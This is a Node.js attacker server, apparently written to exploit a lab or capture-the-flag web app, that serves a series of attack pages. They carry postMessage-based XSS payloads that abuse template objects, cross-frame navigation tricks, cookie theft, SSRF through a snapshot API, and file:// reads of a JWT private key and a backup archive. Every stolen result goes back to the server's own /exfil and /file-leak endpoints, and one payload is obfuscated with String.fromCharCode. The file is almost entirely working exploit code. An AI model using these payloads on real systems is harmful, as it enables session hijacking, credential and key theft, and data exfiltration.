import http from 'node:http';
import { URL } from 'node:url';

const port = Number(process.env.ATTACK_PORT || 8099);
const events = [];
let fileLeakSummary = null;
let archiveSummary = null;

const server = http.createServer((req, res) => {
  const u = new URL(req.url, `http://${req.headers.host || '127.0.0.1'}`);
  if (u.pathname === '/slow') {
    res.writeHead(200, { 'Content-Type': 'text/plain', 'Cache-Control': 'no-store' });
    res.write(' ');
    const timer = setInterval(() => {
      if (res.writableEnded) return clearInterval(timer);
      res.write(' ');
    }, 1000);
    setTimeout(() => { clearInterval(timer); if (!res.writableEnded) res.end(); }, 20000);
    req.on('close', () => clearInterval(timer));
    return;
  }
  if (u.pathname === '/attack') {
    const app = u.searchParams.get('app') || 'http://web:3000';
    const id = u.searchParams.get('id') || '';
    const config = JSON.stringify({ app, id, origin: `${u.protocol}//${u.host}` });
    const html = `<!doctype html><meta charset="utf-8"><title>review</title>
<pre id="log">starting</pre><script>
const c=${config}, out=document.querySelector('#log');
function say(s){out.textContent+='\\n'+s;fetch(c.origin+'/event?m='+encodeURIComponent(s),{mode:'no-cors'}).catch(()=>{});}
const p=window.open(c.app+'/preview/'+encodeURIComponent(c.id),'reviewpreview');
if(!p){say('popup-blocked');}else{
 say('popup-opened'); let n=0;
 const timer=setInterval(()=>{
   n++;
   try{
     const count=p.frames.length;
     if(count>0){
       say('frames='+count+' attempt='+n);
       p.frames[0].location=c.origin+'/evil';
       say('child-navigated'); clearInterval(timer);
     }
   }catch(e){say('err='+e.name+':'+e.message);}
   if(n>100){clearInterval(timer);say('timeout');}
 },100);
}
</script>`;
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
    res.end(html);
    return;
  }
  if (u.pathname === '/direct') {
    const app = u.searchParams.get('app') || 'http://web:3000';
    const id = u.searchParams.get('id') || '';
    const config = JSON.stringify({ app, id, origin: `${u.protocol}//${u.host}` });
    const html = `<!doctype html><meta charset="utf-8"><title>direct</title>
<pre id="log">starting</pre><script>
const c=${config}, out=document.querySelector('#log');
function say(s){out.textContent+='\\n'+s;fetch(c.origin+'/event?m='+encodeURIComponent(s),{mode:'no-cors'}).catch(()=>{});}
const strings=['<img src=x onerror="fetch(\\'${u.protocol}//${u.host}/exfil\\',{method:\\'POST\\',mode:\\'no-cors\\',body:JSON.stringify({stage:\\'cookie\\',cookie:document.cookie})})">'];
strings.raw=strings.slice();
const message={type:'render-embed:metadata',metadata:{hostname:{_$litType$:1,strings,values:[]},title:'t',url:'u'}};
const p=window.open(c.app+'/preview/'+encodeURIComponent(c.id),'reviewpreview');
if(!p){say('popup-blocked');}else{say('popup-opened');let n=0;const timer=setInterval(()=>{try{p.postMessage(message,'*');say('posted-direct-'+(++n));}catch(e){say('post-error='+e.name+':'+e.message);}if(n>=20)clearInterval(timer);},100);}
</script>`;
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
    res.end(html);
    return;
  }
  if (u.pathname === '/direct-canary') {
    const app = u.searchParams.get('app') || 'http://web:3000';
    const id = u.searchParams.get('id') || '';
    const origin = `${u.protocol}//${u.host}`;
    const config = JSON.stringify({ app, id, origin });
    const html = `<!doctype html><meta charset="utf-8"><title>direct-canary</title>
<pre id="log">starting</pre><script>
const c=${config}, out=document.querySelector('#log');
function say(s){out.textContent+='\\n'+s;fetch(c.origin+'/event?m='+encodeURIComponent(s),{mode:'no-cors'}).catch(()=>{});}
const strings=['<img src=x onerror="fetch(\\'${origin}/event?m=xss-fired\\',{mode:\\'no-cors\\'})">'];
strings.raw=strings.slice();
const message={type:'render-embed:metadata',metadata:{hostname:{_$litType$:1,strings,values:[]},title:'t',url:'u'}};
const p=window.open(c.app+'/preview/'+encodeURIComponent(c.id),'reviewpreview');
if(!p){say('popup-blocked');}else{say('popup-opened');let n=0;const timer=setInterval(()=>{say('tick-'+(++n));try{p.postMessage(message,'*');say('posted-direct-'+n);}catch(e){say('post-error='+e.name+':'+e.message);}if(n>=20)clearInterval(timer);},100);}
</script>`;
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
    res.end(html);
    return;
  }
  if (u.pathname === '/named-canary') {
    const app = u.searchParams.get('app') || 'http://web:3000';
    const id = u.searchParams.get('id') || '';
    const origin = `${u.protocol}//${u.host}`;
    const config = JSON.stringify({ app, id, origin });
    const html = `<!doctype html><meta charset="utf-8"><title>named-canary</title>
<pre id="log">starting</pre><script>
const c=${config}, out=document.querySelector('#log');
function say(s){out.textContent+='\\n'+s;fetch(c.origin+'/event?m='+encodeURIComponent(s),{mode:'no-cors'}).catch(()=>{});}
const p=window.open(c.app+'/preview/'+encodeURIComponent(c.id),'reviewpreview');
if(!p){say('popup-blocked');}else{say('popup-opened');let n=0;const timer=setInterval(()=>{try{const child=p.frames[0];child.name='renderTarget';say('named-'+(++n));window.open(c.origin+'/evil-canary','renderTarget');say('targeted-'+n);}catch(e){say('name-error='+e.name+':'+e.message);}if(n>=20)clearInterval(timer);},100);}
</script>`;
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
    res.end(html);
    return;
  }
  if (u.pathname === '/open-canary') {
    const app = u.searchParams.get('app') || 'http://web:3000';
    const id = u.searchParams.get('id') || '';
    const origin = `${u.protocol}//${u.host}`;
    const config = JSON.stringify({ app, id, origin });
    const html = `<!doctype html><meta charset="utf-8"><title>open-canary</title>
<pre id="log">starting</pre><script>
const c=${config}, out=document.querySelector('#log');
function say(s){out.textContent+='\\n'+s;fetch(c.origin+'/event?m='+encodeURIComponent(s),{mode:'no-cors'}).catch(()=>{});}
const p=window.open(c.app+'/preview/'+encodeURIComponent(c.id),'reviewpreview');
if(!p){say('popup-blocked');}else{say('popup-opened');let n=0;const timer=setInterval(()=>{try{const child=p.frames[0];say('child-'+(++n));child.open(c.origin+'/evil-canary','_self');say('child-opened-'+n);}catch(e){say('open-error='+e.name+':'+e.message);}if(n>=20)clearInterval(timer);},100);}
</script>`;
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
    res.end(html);
    return;
  }
  if (u.pathname === '/nested-canary') {
    const app = u.searchParams.get('app') || 'http://web:3000';
    const id = u.searchParams.get('id') || '';
    const origin = `${u.protocol}//${u.host}`;
    const config = JSON.stringify({ app, id, origin });
    const html = `<!doctype html><meta charset="utf-8"><title>nested-canary</title>
<pre id="log">starting</pre><iframe id="preview" src="${app}/preview/${encodeURIComponent(id)}"></iframe><script>
const c=${config}, out=document.querySelector('#log'); let done=false;
function say(s){out.textContent+='\\n'+s;fetch(c.origin+'/event?m='+encodeURIComponent(s),{mode:'no-cors'}).catch(()=>{});}
const timer=setInterval(()=>{if(done)return;try{const f=document.querySelector('#preview').contentWindow;const child=f.frames[0];if(!child)return;done=true;clearInterval(timer);say('found-grandchild');child.location=c.origin+'/evil-canary';say('child-navigated');}catch(e){say('nav-error='+e.name+':'+e.message);done=true;clearInterval(timer);}},100);
</script>`;
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
    res.end(html);
    return;
  }
  if (u.pathname === '/nested-item-canary') {
    const app = u.searchParams.get('app') || 'http://web:3000';
    const id = u.searchParams.get('id') || '';
    const origin = `${u.protocol}//${u.host}`;
    const config = JSON.stringify({ app, id, origin });
    const html = `<!doctype html><meta charset="utf-8"><title>nested-item-canary</title>
<pre id="log">starting</pre><iframe id="preview" src="${app}/preview/${encodeURIComponent(id)}"></iframe><script>
const c=${config}, out=document.querySelector('#log'); let done=false;
fetch(c.origin+'/slow?keepalive=1').catch(()=>{});
function say(s){out.textContent+='\\n'+s;fetch(c.origin+'/event?m='+encodeURIComponent(s),{mode:'no-cors'}).catch(()=>{});}
window.addEventListener('message',e=>{if(e.data&&e.data.stage)fetch(c.origin+'/exfil',{method:'POST',mode:'no-cors',body:JSON.stringify(e.data)}).catch(()=>{});});
const timer=setInterval(()=>{if(done)return;try{const f=document.querySelector('#preview').contentWindow;const frames=f.frames;const length=frames.length;if(length<1)return;say('length-'+length);const child=frames.item(0);if(!child)return;done=true;clearInterval(timer);say('found-item');child.location=c.origin+'/evil-canary';say('child-navigated');}catch(e){say('item-error='+e.name+':'+e.message);done=true;clearInterval(timer);}},100);
</script>`;
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
    res.end(html);
    return;
  }
  if (u.pathname === '/about-canary') {
    const app = u.searchParams.get('app') || 'http://web:3000';
    const id = u.searchParams.get('id') || '';
    const origin = `${u.protocol}//${u.host}`;
    const config = JSON.stringify({ app, id, origin });
    const html = `<!doctype html><meta charset="utf-8"><title>about-canary</title>
<pre id="log">starting</pre><script>
const c=${config}, out=document.querySelector('#log');
function say(s){out.textContent+='\\n'+s;fetch(c.origin+'/event?m='+encodeURIComponent(s),{mode:'no-cors'}).catch(()=>{});}
const p=window.open(c.app+'/preview/'+encodeURIComponent(c.id),'reviewpreview');
if(!p){say('popup-blocked');}else{say('popup-opened');let n=0;const timer=setInterval(()=>{try{if(p.frames.length<1)return;const child=p.frames[0];say('child-'+(++n));child.location='about:blank';say('about-set');clearInterval(timer);setTimeout(()=>{try{const d=child.document;say('doc-accessible='+!!d);const s=d.createElement('script');s.textContent=${JSON.stringify(`const strings=['<img src=x onerror="fetch('${origin}/event?m=xss-fired',{mode:'no-cors'})">'];strings.raw=strings.slice();parent.postMessage({type:'render-embed:metadata',metadata:{hostname:{_$litType$:1,strings,values:[]},title:'t',url:'u'}},'*');`)};d.documentElement.appendChild(s);say('injected');}catch(e){say('inject-error='+e.name+':'+e.message);}},300);}catch(e){say('about-error='+e.name+':'+e.message);}if(n>=20)clearInterval(timer);},100);}
</script>`;
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
    res.end(html);
    return;
  }
  if (u.pathname === '/nested') {
    const suffix = u.search ? u.search : '';
    res.writeHead(302, { Location: `/nested-cookie${suffix}`, 'Cache-Control': 'no-store' });
    res.end();
    return;
  }
  if (u.pathname === '/nested-legacy') {
    const app = u.searchParams.get('app') || 'http://web:3000';
    const id = u.searchParams.get('id') || '';
    const config = JSON.stringify({ app, id, origin: `${u.protocol}//${u.host}` });
const html = `<!doctype html><meta charset="utf-8"><title>nested</title>
<pre id="log">starting</pre><iframe id="preview" src="${app}/preview/${encodeURIComponent(id)}"></iframe><script>
const c=${config}, out=document.querySelector('#log'); let done=false;
fetch(c.origin+'/slow?keepalive=1').catch(()=>{});
function say(s){out.textContent+='\\n'+s;fetch(c.origin+'/event?m='+encodeURIComponent(s),{mode:'no-cors'}).catch(()=>{});}
window.addEventListener('message',e=>{if(e.data&&e.data.stage)fetch(c.origin+'/exfil',{method:'POST',mode:'no-cors',body:JSON.stringify(e.data)}).catch(()=>{});});
const timer=setInterval(()=>{
 if(done)return; let gc;
 try{const f=document.querySelector('#preview').contentWindow;gc=f.frames[0];if(!gc)return;done=true;clearInterval(timer);say('found-grandchild');gc.location='about:blank';say('navigated-about-blank');}
 catch(e){if(!done && e.name!=='SecurityError')say('nav-error='+e.name+':'+e.message);return;}
 setTimeout(()=>{
   try{const d=gc.document;say('blank-document-accessible='+!!d);const s=d.createElement('script');s.textContent=` + JSON.stringify(`const strings=['<img src=x onerror="(async()=>{parent.postMessage({stage:\\'popup-start\\'},\\'*\\');const q=window.open(\\'/preview/${id}\\',\\'authprobe\\');parent.postMessage({stage:q?\\'popup-opened\\':\\'popup-blocked\\'},\\'*\\');if(!q)return;let done=false,last=\\'\\';const inject=()=>{if(done)return;try{const href=q.location.href;if(href!==last){last=href;parent.postMessage({stage:\\'popup-href\\',href},\\'*\\')}if(!href.startsWith(location.origin+\\'/preview/\\'))return;const d=q.document;if(!d.documentElement)return;done=true;q.eval(String.fromCharCode(119,105,110,100,111,119,46,111,112,101,110,101,114,46,112,97,114,101,110,116,46,112,111,115,116,77,101,115,115,97,103,101,40,123,115,116,97,103,101,58,39,101,118,97,108,45,105,110,110,101,114,39,125,44,39,42,39,41);parent.postMessage({stage:\\'popup-eval-called\\'},\\'*\\')}catch(e){parent.postMessage({stage:\\'apierr\\',error:String(e)},\\'*\\')}};q.addEventListener(\\'load\\',inject);const retry=setInterval(()=>{inject();if(done)clearInterval(retry)},300);setTimeout(inject,1500)})()">'];strings.raw=strings.slice();parent.postMessage({type:'render-embed:metadata',metadata:{hostname:{_$litType$:1,strings,values:[]},title:'t',url:'u'}},'*');`) + `;d.documentElement.appendChild(s);say('script-injected');}
   catch(e){say('inject-error='+e.name+':'+e.message);}
 },1200);
},100);
</script>`;
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
    res.end(html);
    return;
  }
  if (u.pathname === '/nested-cookie') {
    const app = u.searchParams.get('app') || 'http://web:3000';
    const id = u.searchParams.get('id') || '';
    const origin = `${u.protocol}//${u.host}`;
    const config = JSON.stringify({ app, id, origin });
    const popupPayload = `(async()=>{try{parent.postMessage({stage:'popup-start'},'*');const q=window.open('/preview/${id}','authprobe');parent.postMessage({stage:q?'popup-opened':'popup-blocked'},'*');if(!q)return;await new Promise(r=>setTimeout(r,5000));let href='',cookie='',error='';try{href=q.location.href;cookie=q.document.cookie}catch(e){error=String(e)}parent.postMessage({stage:'cookie',href,cookie,error},'*')}catch(e){parent.postMessage({stage:'xss-error',error:String(e)},'*')}})()`;
    const injected = `const strings=[${JSON.stringify(`<img src=x onerror="${popupPayload}">`)}];strings.raw=strings.slice();parent.postMessage({type:'render-embed:metadata',metadata:{hostname:{_$litType$:1,strings,values:[]},title:'t',url:'u'}},'*');`;
    const html = `<!doctype html><meta charset="utf-8"><title>nested-cookie</title>
<pre id="log">starting</pre><iframe id="preview" src="${app}/preview/${encodeURIComponent(id)}"></iframe><script>
const c=${config}, out=document.querySelector('#log'); let done=false;
fetch(c.origin+'/slow?keepalive=1').catch(()=>{});
function say(s){out.textContent+='\\n'+s;fetch(c.origin+'/event?m='+encodeURIComponent(s),{mode:'no-cors'}).catch(()=>{});}
window.addEventListener('message',e=>{if(e.data&&e.data.stage)fetch(c.origin+'/exfil',{method:'POST',mode:'no-cors',body:JSON.stringify(e.data)}).catch(()=>{});});
const timer=setInterval(()=>{
 if(done)return; let gc;
 try{const f=document.querySelector('#preview').contentWindow;gc=f.frames[0];if(!gc)return;done=true;clearInterval(timer);say('found-grandchild');gc.location='about:blank';say('navigated-about-blank');}
 catch(e){if(!done && e.name!=='SecurityError')say('nav-error='+e.name+':'+e.message);return;}
 setTimeout(()=>{
  try{const d=gc.document;say('blank-document-accessible='+!!d);d.open();d.write('<!doctype html><script>'+${JSON.stringify(injected)}+'<\\/script>');d.close();say('script-written');}
  catch(e){say('inject-error='+e.name+':'+e.message);}
 },1200);
},100);
</script>`;
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
    res.end(html);
    return;
  }
  if (u.pathname === '/crossfetch') {
    const target = u.searchParams.get('target') || 'http://172.20.0.1:18099/event?m=ssrf-cookie-probe';
    const api = 'http://web:3000/api/snapshot';
    const html = `<!doctype html><meta charset="utf-8"><title>probe</title><p>cookie probe</p><script>
fetch(${JSON.stringify(api)},{method:'POST',mode:'no-cors',credentials:'include',body:JSON.stringify({url:${JSON.stringify(target)}})}).then(()=>fetch(${JSON.stringify(`${u.protocol}//${u.host}/event?m=crossfetch-sent`)},{mode:'no-cors'})).catch(e=>fetch(${JSON.stringify(`${u.protocol}//${u.host}/event?m=crossfetch-error-`)}+encodeURIComponent(String(e)),{mode:'no-cors'}));
</script>`;
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
    res.end(html);
    return;
  }
  if (u.pathname === '/file-frame') {
    const target = u.searchParams.get('target') || 'file:///app/.local/jwt-private';
    const zoom = Number(u.searchParams.get('zoom') || '1');
    const safeZoom = Number.isFinite(zoom) && zoom > 0 && zoom <= 8 ? zoom : 1;
    const html = `<!doctype html><meta charset="utf-8"><style>
html,body{margin:0;width:100%;height:100%;overflow:hidden;background:white}
iframe{border:0;width:${100 / safeZoom}%;height:${100 / safeZoom}%;transform:scale(${safeZoom});transform-origin:top left}
</style><iframe src="${target.replace(/&/g, '&amp;').replace(/"/g, '&quot;')}"></iframe>`;
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
    res.end(html);
    return;
  }
  if (u.pathname === '/file-js-bridge') {
    const target = u.searchParams.get('target') || 'file:///app/.local/jwt-private';
    const callback = `${u.protocol}//${u.host}`;
    const config = JSON.stringify({ target, callback });
    const bridgeCode = `(async()=>{try{await fetch('${callback}/event?m=file-js-ran',{mode:'no-cors'});const text=document.body.innerText;const selection=String(window.getSelection?.()||'');let xhrStatus=null,xhrLength=null,xhrError='';try{const x=await new Promise((resolve,reject)=>{const q=new XMLHttpRequest();q.open('GET',${JSON.stringify(target)});q.responseType='arraybuffer';q.onload=()=>resolve(q);q.onerror=()=>reject(new Error('xhr'));q.send();});xhrStatus=x.status;xhrLength=x.response?.byteLength??null;}catch(e){xhrError=String(e);}await fetch('${callback}/file-leak',{method:'POST',mode:'no-cors',headers:{'Content-Type':'application/json'},body:JSON.stringify({length:text.length,header:text.includes('BEGIN PRIVATE KEY'),footer:text.includes('END PRIVATE KEY'),selectionLength:selection.length,selectionHeader:selection.includes('BEGIN PRIVATE KEY'),selectionTs:selection.includes('export'),xhrStatus,xhrLength,xhrError})});}catch(e){await fetch('${callback}/event?m=file-js-error',{mode:'no-cors'}).catch(()=>{});}})()`;
    const html = `<!doctype html><meta charset="utf-8"><title>file bridge</title>
<pre id="log">starting</pre><script>
const c=${config}, out=document.querySelector('#log');
function say(s){out.textContent+='\\n'+s;fetch(c.callback+'/event?m='+encodeURIComponent(s),{mode:'no-cors'}).catch(()=>{});}
const p=window.open('about:blank','file-reader');
if(!p){say('popup-blocked');}else{
  say('popup-opened');
  p.location=c.target;
  setTimeout(()=>{
    try{
      const code=${JSON.stringify(bridgeCode)};
      p.location='javascript:'+code;
      say('javascript-assigned');
    }catch(e){say('javascript-error='+e.name+':'+e.message);}
  },2500);
}
</script>`;
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
    res.end(html);
    return;
  }
  if (u.pathname === '/file-leak' && req.method === 'POST') {
    let body = '';
    req.setEncoding('utf8');
    req.on('data', chunk => { body += chunk; });
    req.on('end', () => {
      try { fileLeakSummary = JSON.parse(body); } catch { fileLeakSummary = { parseError: true }; }
      res.writeHead(204, { 'Access-Control-Allow-Origin': '*' });
      res.end();
    });
    return;
  }
  if (u.pathname === '/file-leak-status') {
    res.writeHead(200, { 'Content-Type': 'application/json', 'Cache-Control': 'no-store' });
    res.end(JSON.stringify(fileLeakSummary || { received: false }));
    return;
  }
  if (u.pathname === '/file-archive-bridge') {
    const target = u.searchParams.get('target') || 'file:///app/backup.tar.gz';
    const callback = `${u.protocol}//${u.host}`;
    const targetLiteral = JSON.stringify(target);
    const callbackLiteral = JSON.stringify(`${callback}/archive-summary`);
    const bridgeCode = `(async()=>{const out={target:${targetLiteral}};try{let response;try{response=await fetch(${targetLiteral});}catch(e){out.fetchError=String(e);}if(response){out.status=response.status;out.ok=response.ok;const raw=new Uint8Array(await response.arrayBuffer());out.rawLength=raw.length;let data=raw;if(raw[0]===31&&raw[1]===139){const ds=new DecompressionStream('gzip');data=new Uint8Array(await new Response(new Blob([raw]).stream().pipeThrough(ds)).arrayBuffer());out.gzip=true;}out.tarLength=data.length;const dec=new TextDecoder();const files=[];let off=0;while(off+512<=data.length){const h=data.subarray(off,off+512);let zero=true;for(const b of h){if(b){zero=false;break;}}if(zero)break;const clean=a=>dec.decode(a).replace(/\\0.*$/,'');const name=clean(h.subarray(0,100));const prefix=clean(h.subarray(345,500));const full=prefix?(prefix+'/'+name):name;const size=parseInt(clean(h.subarray(124,136)).trim()||'0',8)||0;const body=data.subarray(off+512,off+512+size);let marker=false;try{marker=/(flag\\{|ctf\\{|private.?key|jwt|secret|password|token=|\\.env)/i.test(dec.decode(body));}catch(_){}files.push({name:full,size,marker});off+=512+Math.ceil(size/512)*512;}out.files=files;out.fileCount=files.length;out.parseOffset=off;}}catch(e){out.error=String(e);}try{await fetch(${callbackLiteral},{method:'POST',mode:'no-cors',headers:{'Content-Type':'application/json'},body:JSON.stringify(out)});}catch(_){} })()`;
    const config = JSON.stringify({ target, callback });
    const html = `<!doctype html><meta charset="utf-8"><title>archive bridge</title>
<pre id="log">starting</pre><script>
const c=${config},out=document.querySelector('#log');
function say(s){out.textContent+='\\n'+s;fetch(c.callback+'/event?m='+encodeURIComponent(s),{mode:'no-cors'}).catch(()=>{});}
const p=window.open('about:blank','archive-reader');
if(!p){say('popup-blocked');}else{say('popup-opened');p.location=c.target;setTimeout(()=>{try{p.location='javascript:'+${JSON.stringify(bridgeCode)};say('javascript-assigned');}catch(e){say('javascript-error='+e.name+':'+e.message);}},2500);}
</script>`;
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
    res.end(html);
    return;
  }
  if (u.pathname === '/archive-summary' && req.method === 'POST') {
    let body = '';
    req.setEncoding('utf8');
    req.on('data', chunk => { body += chunk; });
    req.on('end', () => {
      try { archiveSummary = JSON.parse(body); } catch { archiveSummary = { parseError: true }; }
      res.writeHead(204, { 'Access-Control-Allow-Origin': '*' });
      res.end();
    });
    return;
  }
  if (u.pathname === '/archive-summary-status') {
    res.writeHead(200, { 'Content-Type': 'application/json', 'Cache-Control': 'no-store' });
    res.end(JSON.stringify(archiveSummary || { received: false }));
    return;
  }
  if (u.pathname === '/evil') {
    const origin = `${u.protocol}//${u.host}`;
    const html = `<!doctype html><meta charset="utf-8"><script>
const strings=['<img src=x onerror="(async()=>{try{const r=await fetch(\\'/api/snapshot\\',{method:\\'POST\\',headers:{\\'Content-Type\\':\\'application/json\\'},body:JSON.stringify({url:\\'http://web:3000/\\'})});const t=await r.text();await fetch(\\'${origin}/exfil\\',{method:\\'POST\\',mode:\\'no-cors\\',body:JSON.stringify({stage:\\'api\\',status:r.status,text:t})})}catch(e){fetch(\\'${origin}/exfil\\',{method:\\'POST\\',mode:\\'no-cors\\',body:String(e)})}})()">'];
strings.raw=strings.slice();
parent.postMessage({type:'render-embed:metadata',metadata:{hostname:{_$litType$:1,strings,values:[]},title:'t',url:'u'}},'*');
</script>`;
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
    res.end(html);
    return;
  }
  if (u.pathname === '/evil-canary') {
    const origin = `${u.protocol}//${u.host}`;
    const html = `<!doctype html><meta charset="utf-8"><script>
const strings=['<img src=x onerror="fetch(\\'${origin}/event?m=xss-fired\\',{mode:\\'no-cors\\'})">'];
strings.raw=strings.slice();
parent.postMessage({type:'render-embed:metadata',metadata:{hostname:{_$litType$:1,strings,values:[]},title:'t',url:'u'}},'*');
</script>`;
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
    res.end(html);
    return;
  }
  if (u.pathname === '/event') {
    const item = { method: req.method, message: u.searchParams.get('m'), from: req.socket.remoteAddress, time: new Date().toISOString() };
    events.push(item); console.log('EVENT', JSON.stringify(item));
    res.writeHead(204, { 'Access-Control-Allow-Origin': '*' }); res.end(); return;
  }
  if (u.pathname === '/exfil' && req.method === 'POST') {
    let body = ''; req.setEncoding('utf8'); req.on('data', x => body += x); req.on('end', () => {
      const item = { method: req.method, body, from: req.socket.remoteAddress, time: new Date().toISOString() };
      events.push(item); console.log('EXFIL', JSON.stringify(item));
      res.writeHead(204, { 'Access-Control-Allow-Origin': '*' }); res.end();
    }); return;
  }
  if (u.pathname === '/popup.js') {
    res.writeHead(200, { 'Content-Type': 'application/javascript', 'Cache-Control': 'no-store' });
    const callback = `${u.protocol}//${u.host}`;
    res.end(`new Image().src=${JSON.stringify(callback + '/event?m=popup-script-start')};(async()=>{try{const r=await fetch('/api/snapshot',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({url:'http://web:3000/'})});const text=await r.text();await fetch(${JSON.stringify(callback + '/exfil')},{method:'POST',mode:'no-cors',body:JSON.stringify({stage:'popup-api',status:r.status,text})});try{window.opener.parent.postMessage({stage:'api',status:r.status,text},'*')}catch(_){}}catch(e){await fetch(${JSON.stringify(callback + '/exfil')},{method:'POST',mode:'no-cors',body:JSON.stringify({stage:'popup-apierr',error:String(e)})})}})()`);
    return;
  }
  if (u.pathname === '/events') {
    res.writeHead(200, { 'Content-Type': 'application/json' }); res.end(JSON.stringify(events)); return;
  }
  res.writeHead(404); res.end('not found');
});

server.listen(port, '0.0.0.0', () => console.log(`listening on 0.0.0.0:${port}`));
